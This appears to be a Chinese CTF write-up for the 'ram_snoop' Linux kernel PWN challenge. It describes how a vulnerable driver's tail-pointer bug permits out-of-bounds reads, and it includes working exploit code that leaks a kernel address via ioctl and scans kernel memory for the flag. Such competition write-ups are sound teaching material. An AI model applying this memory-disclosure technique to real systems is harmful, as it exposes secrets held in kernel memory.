---
赛事: 第十九届全国大学生信息安全竞赛（创新实践能力赛）暨第三届“长城杯”网数智安全大赛（防护赛）
年份: 2025
阶段: 初赛（2025-12-28 线上）
题目: ram_snoop
方向: PWN
来源: moyuin.top https://moyuin.top/blog/
抓取时间: 2026-12-13
完整度: 完整
---

# ram_snoop PWN Writeup

## 题面

> That’s where the flag is hidden.

## 公开题解

### 来源：moyuin.top

> 原文：https://moyuin.top/blog/

### Ram\_snoop

通过分析题目提供的 `start.sh` 和 `rootfs` 结构，可以确定这是一个典型的 Linux Kernel Pwn 环境：

- **内核模块**：加载了 `babydev.ko`，并创建了设备 `/dev/noc`。
- **目标进程**：`init` 脚本启动了 `/home/eatFlag`。
- **Flag 状态**：`eatFlag` 进程启动后会读取 `/flag` 到内存中，随后**删除磁盘上的 flag 文件**并进入无限 `sleep`。这意味着 Flag 仅存在于该进程的堆栈或堆内存中。
  我们可以通过大量 `write` 操作将 `tail` 推到一个极大的值，从而解除 `dev_read` 对偏移量的限制，实现对 `global_buf` 之后大范围内核内存的任意读取。

核心 Exploit 代码：

```
// 获取泄露的内核地址
struct info leak;
ioctl(fd, 0x83170405, &leak);
unsigned long base = leak.global_buf;

// 增加 tail 指针以解锁 read 权限
char junk[0x10000];
memset(junk, 'A', 0x10000);
for (int i = 0; i < 2048; i++) {
    lseek(fd, 0, SEEK_SET);
    write(fd, junk, 0x10000);
}

//暴力扫描 global_buf 之后的内存
char buf[0x1000];
for (unsigned long off = 0; off < 0x8000000; off += 0x1000) {
    lseek(fd, off, SEEK_SET);
    ssize_t n = read(fd, buf, 0x1000);
    if (n > 0) {
        char *res = memmem(buf, n, "flag{", 5);
        if (res) {
            printf("[!] FOUND FLAG: %s\n", res);
            break;
        }
    }
}
```

转为 base64 后放入 nc 里面，最终得到 flag。
![image](https://moyuin.top/images/%E9%95%BF%E5%9F%8E%E6%9D%AF/ram-snoop-1.png)

